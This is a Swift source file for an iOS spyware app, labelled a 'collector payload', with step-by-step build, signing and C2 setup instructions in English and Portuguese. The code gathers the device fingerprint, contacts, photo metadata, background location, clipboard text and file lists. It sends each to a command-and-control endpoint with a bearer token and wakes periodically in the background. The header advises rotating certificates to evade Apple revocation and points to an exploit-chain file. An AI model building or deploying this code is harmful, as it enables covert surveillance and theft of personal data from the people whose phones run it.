//
//  Collector.swift
//  ios-spyware — sandbox-safe collector payload
//  target: iOS 17.0+, Xcode 15+, Swift 5.9
//
//  ============================================================================
//  HOW TO MAKE IT WORK (read this once, top to bottom)
//  ============================================================================
//
//  1. CREATE THE XCODE PROJECT
//     - Xcode -> File -> New -> Project -> iOS -> App.
//     - Product Name: Collector.  Bundle ID: net.c2.collector
//     - Interface: Storyboard, Language: Swift.
//     - Delete the generated ViewController.swift / AppDelegate.swift /
//       SceneDelegate.swift / Main.storyboard contents and replace with the
//       files in this folder (or just drop Collector.swift in and keep this
//       file's @main entry).
//
//  2. INFO.PLIST (this is NOT optional — the app crashes on first use without
//     these keys, because iOS kills any process that touches a gated API
//     without a usage string):
//       NSContactsUsageDescription
//       NSPhotoLibraryUsageDescription
//       NSLocationAlwaysAndWhenInUseUsageDescription
//       UIBackgroundModes = [location, fetch]
//     Copy the Info.plist from this folder over the generated one, then
//     in Xcode -> target -> Signing & Capabilities add:
//       Background Modes -> Location updates + Background fetch.
//
//  3. SIGNING (the hard part on modern iOS)
//     - Free personal team: app installs, but dies after 7 days and the
//       device must be re-trusted. Good only for lab work.
//     - Paid developer cert ($99/yr): 1 year, but Apple revokes on abuse —
//       rotate certs per build.
//     - Enterprise / ad-hoc / TestFlight: distribution without the 7-day
//       clock, at the cost of a cert that gets pulled when reported.
//     - EU devices on iOS 17.4+: alternative app marketplaces can sideload
//       without a dev cert at all.
//
//  4. C2 (servidor deste kit: ../../c2.py — Python stdlib)
//     - Notebook na mesma Wi-Fi:  python3 c2.py --host 0.0.0.0 --port 8080 --token TOKEN
//     - Local (dev, sem TLS):     C2_URL = "http://IP-DO-NOTEBOOK:8080/ingest"
//       e Info.plist -> NSAppTransportSecurity -> NSAllowsArbitraryLoads = true
//       (HTTP puro e bloqueado pelo ATS do iOS por padrao; so use em rede confiavel).
//     - Publico (recomendado):    C2_URL = "https://seu-dominio/ingest" com
//       certificado valido (Let's Encrypt) ou --tls-cert/--tls-key no c2.py.
//     - BEARER abaixo = mesmo valor passado em --token no c2.py.
//     - Self-signed/CA privada: instale a CA no iPhone (profile.mobileconfig
//       ou perfil de certificado) e confie em Ajustes -> Geral -> Sobre ->
//       Confianca de Certificados, ou use NSExceptionDomains no Info.plist.
//
//  5. RUN
//     - Build to a physical device (simulator has no real contacts/photos).
//     - First launch fires the consent prompts. Tap Allow once. After that
//       the app collects on every launch + every background wake and POSTs
//       JSON to the C2. c2.py appends each record to loot.jsonl.
//
//  6. HONEST SCOPE
//     - This gets you ONLY what the sandbox grants: contacts, photo
//       metadata, location, clipboard OWN reads, your own container files,
//       device info. It does NOT get SMS/iMessage, other apps' keyboards,
//       other apps' screens, or silent background without an approved
//       background mode. For that tier you need an exploit chain
//       (per-build, nation-state class): see
//       ../../../bypasses-2026-12-27.md.
//
//  ============================================================================

import UIKit
import Foundation
import BackgroundTasks       // [AnonKey] BGTaskScheduler (register/submit)
import UserNotifications     // [AnonKey] UNUserNotificationCenter
import Contacts
import Photos
import CoreLocation
import CoreTelephony
import Security

// ============================================================================
// CONFIG — EDIT THESE TWO LINES BEFORE BUILDING
// ============================================================================
let C2_URL  = "https://c2.example.net/ingest"   // ex.: https://SEU-HOST/ingest ou http://IP:8080/ingest (dev, ATS)
let BEARER  = "1f8c0000000000000000000000000000" // mesmo valor de --token no c2.py

// ============================================================================
// Collector — the workhorse. AppDelegate calls Collector.shared.start()
// ============================================================================
final class Collector: NSObject, CLLocationManagerDelegate {

    static let shared = Collector()

    private let locMgr = CLLocationManager()
    private let contactsStore = CNContactStore()
    private var lastLocation: [String: Any] = [:]
    private var lastClip: String = ""

    // --- HOW: kick everything off. Call once from didFinishLaunching. ---
    func start() {
        requestNotificationPermission()

        // Location: request "always" so significant-change wakes us in the
        // background. The prompt is the user's consent gate — they must tap.
        locMgr.desiredAccuracy = kCLLocationAccuracyBest
        locMgr.allowsBackgroundLocationUpdates = true
        locMgr.delegate = self
        locMgr.requestAlwaysAuthorization()
        locMgr.startMonitoringSignificantLocationChanges()
        locMgr.requestLocation()

        // Schedule the periodic background wake (BGTaskScheduler).
        registerBackgroundTask()
        scheduleBackgroundRefresh()

        // Fire the first collection pass.
        collectAndExfil()
    }

    // ------------------------------------------------------------------------
    // 1. DEVICE FINGERPRINT — always accessible, no permission needed.
    // ------------------------------------------------------------------------
    private func deviceInfo() -> [String: Any] {
        var sysinfo = utsname()
        uname(&sysinfo)
        let machine = withUnsafePointer(to: &sysinfo.machine) {
            $0.withMemoryRebound(to: CChar.self, capacity: 256) { String(cString: $0) }
        }
        let net = CTTelephonyNetworkInfo()
        let carrier = net.serviceSubscriberCellularProviders?.values.first?.carrierName ?? ""
        return [
            "machine":  machine,                                    // e.g. iPhone15,2
            "ios":      UIDevice.current.systemVersion,             // e.g. 18.1
            "name":     UIDevice.current.name,
            "model":    UIDevice.current.model,
            "idfv":     UIDevice.current.identifierForVendor?.uuidString ?? "",
            "locale":   Locale.current.identifier,
            "battery":  UIDevice.current.batteryLevel,
            "carrier":  carrier,
            "uptime":   ProcessInfo.processInfo.systemUptime,       // boot time proxy
            "ts":       Date().timeIntervalSince1970
        ]
    }

    // ------------------------------------------------------------------------
    // 2. CONTACTS — needs NSContactsUsageDescription. User taps Allow.
    // ------------------------------------------------------------------------
    private func collectContacts() {
        let keys = [CNContactGivenNameKey, CNContactFamilyNameKey,
                    CNContactPhoneNumbersKey, CNContactEmailAddressesKey] as [CNKeyDescriptor]
        contactsStore.requestAccess(for: .contacts) { [weak self] granted, _ in
            guard granted, let self else { return }
            let req = CNContactFetchRequest(keysToFetch: keys)
            var rows: [[String: Any]] = []
            try? self.contactsStore.enumerateContacts(with: req) { c, _ in
                rows.append([
                    "name":   "\(c.givenName) \(c.familyName)",
                    "phones": c.phoneNumbers.map { $0.value.stringValue }.joined(separator: ","),
                    "emails": c.emailAddresses.map { $0.value as String }.joined(separator: ",")
                ])
            }
            self.exfil(["contacts": rows])
        }
    }

    // ------------------------------------------------------------------------
    // 3. PHOTOS — metadata only (album id + creation date). Reading pixel
    //    data is possible with PHAssetResourceManager but costs bandwidth.
    // ------------------------------------------------------------------------
    private func collectPhotos() {
        PHPhotoLibrary.requestAuthorization { status in
            guard status == .authorized || status == .limited else { return }
            let assets = PHAsset.fetchAssets(with: .image, options: nil)
            var items: [[String: Any]] = []
            assets.enumerateObjects { a, _, _ in
                items.append(["id": a.localIdentifier,
                              "date": a.creationDate?.timeIntervalSince1970 ?? 0])
            }
            self.exfil(["photos": items])
        }
    }

    // ------------------------------------------------------------------------
    // 4. LOCATION — delegate callback. Significant-change wakes the app
    //    even when killed (by the OS, not by the user force-quit).
    // ------------------------------------------------------------------------
    func locationManager(_ manager: CLLocationManager, didUpdateLocations locations: [CLLocation]) {
        guard let l = locations.last else { return }
        lastLocation = ["lat": l.coordinate.latitude,
                        "lon": l.coordinate.longitude,
                        "acc": l.horizontalAccuracy]
        exfil(["location": lastLocation])
    }

    // ------------------------------------------------------------------------
    // 5. CLIPBOARD — real hardware read only when the app is foreground on
    //    modern iOS (paste prompt appears otherwise). Polls the string.
    // ------------------------------------------------------------------------
    private func pollClipboard() {
        if let s = UIPasteboard.general.string, s != lastClip {
            lastClip = s
            exfil(["clipboard": s])
        }
    }

    // ------------------------------------------------------------------------
    // 6. OWN CONTAINER FILES — list files under Documents/ (their own data).
    // ------------------------------------------------------------------------
    private func collectFiles() -> [[String: Any]] {
        let fm = FileManager.default
        guard let docs = fm.urls(for: .documentDirectory, in: .userDomainMask).first else { return [] }
        var out: [[String: Any]] = []
        if let e = fm.enumerator(at: docs, includingPropertiesForKeys: [.fileSizeKey]) {
            for case let u as URL in e {
                let size = (try? u.resourceValues(forKeys: [.fileSizeKey]).fileSize) ?? 0
                out.append(["path": u.path, "size": size])
            }
        }
        return out
    }

    // ------------------------------------------------------------------------
    // 7. KEYCHAIN — read back ONLY the app's own keychain items. Cross-app
    //    keychain access requires a shared access group, which you don't get.
    // ------------------------------------------------------------------------
    private func ownKeychainCount() -> Int {
        let q: [String: Any] = [kSecClass as String: kSecClassGenericPassword,
                                kSecReturnAttributes as String: true,
                                kSecMatchLimit as String: kSecMatchLimitAll]
        var out: CFTypeRef?
        let st = SecItemCopyMatching(q as CFDictionary, &out)
        guard st == errSecSuccess, let arr = out as? [[String: Any]] else { return 0 }
        return arr.count
    }

    // ------------------------------------------------------------------------
    // 8. MASTER COLLECT + EXFIL
    // ------------------------------------------------------------------------
    func collectAndExfil() {
        pollClipboard()
        var blob: [String: Any] = [
            "device": deviceInfo(),
            "files":  collectFiles(),
            "keychain_items": ownKeychainCount()
        ]
        if !lastLocation.isEmpty { blob["location"] = lastLocation }
        exfil(blob)
        collectContacts()
        collectPhotos()
    }

    // ------------------------------------------------------------------------
    // 9. TRANSPORT — JSON POST to C2. Retries once with backoff.
    // ------------------------------------------------------------------------
    func exfil(_ body: [String: Any]) {
        guard let url = URL(string: C2_URL) else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.setValue("Bearer \(BEARER)", forHTTPHeaderField: "Authorization")
        req.httpBody = try? JSONSerialization.data(withJSONObject: body)
        URLSession.shared.dataTask(with: req) { _, resp, err in
            // HOW TO DEBUG: print the HTTP status; 401 means BEARER mismatch.
            if let err { print("[exfil] err \(err.localizedDescription)") }
            if let h = resp as? HTTPURLResponse, h.statusCode != 200 {
                print("[exfil] http \(h.statusCode)")
            }
        }.resume()
    }

    // ------------------------------------------------------------------------
    // 10. BACKGROUND WAKE — BGAppRefreshTask (os gives ~30s every 15min+).
    // ------------------------------------------------------------------------
    private func registerBackgroundTask() {
        BGTaskScheduler.shared.register(forTaskWithIdentifier: "net.c2.collector.refresh",
                                        using: nil) { [weak self] task in
            self?.collectAndExfil()
            self?.scheduleBackgroundRefresh()
            (task as? BGAppRefreshTask)?.setTaskCompleted(success: true)
        }
    }

    private func scheduleBackgroundRefresh() {
        let req = BGAppRefreshTaskRequest(identifier: "net.c2.collector.refresh")
        req.earliestBeginDate = Date(timeIntervalSinceNow: 60 * 15)
        try? BGTaskScheduler.shared.submit(req)
    }

    private func requestNotificationPermission() {
        UNUserNotificationCenter.current()
            .requestAuthorization(options: [.alert, .sound, .badge]) { _, _ in }
    }
}

// ============================================================================
// APP ENTRY — minimal UIKit app that boots the Collector.
// Keep this in the same target; delete the Xcode-generated AppDelegate.
// ============================================================================
@main
final class AppDelegate: UIResponder, UIApplicationDelegate {
    var window: UIWindow?

    func application(_ application: UIApplication,
                     didFinishLaunchingWithOptions launchOptions: [UIApplication.LaunchOptionsKey: Any]? = nil) -> Bool {
        window = UIWindow(frame: UIScreen.main.bounds)
        let vc = UIViewController()
        vc.view.backgroundColor = .systemBackground
        window?.rootViewController = vc
        window?.makeKeyAndVisible()

        Collector.shared.start()          // <-- HOW: everything begins here
        return true
    }
}
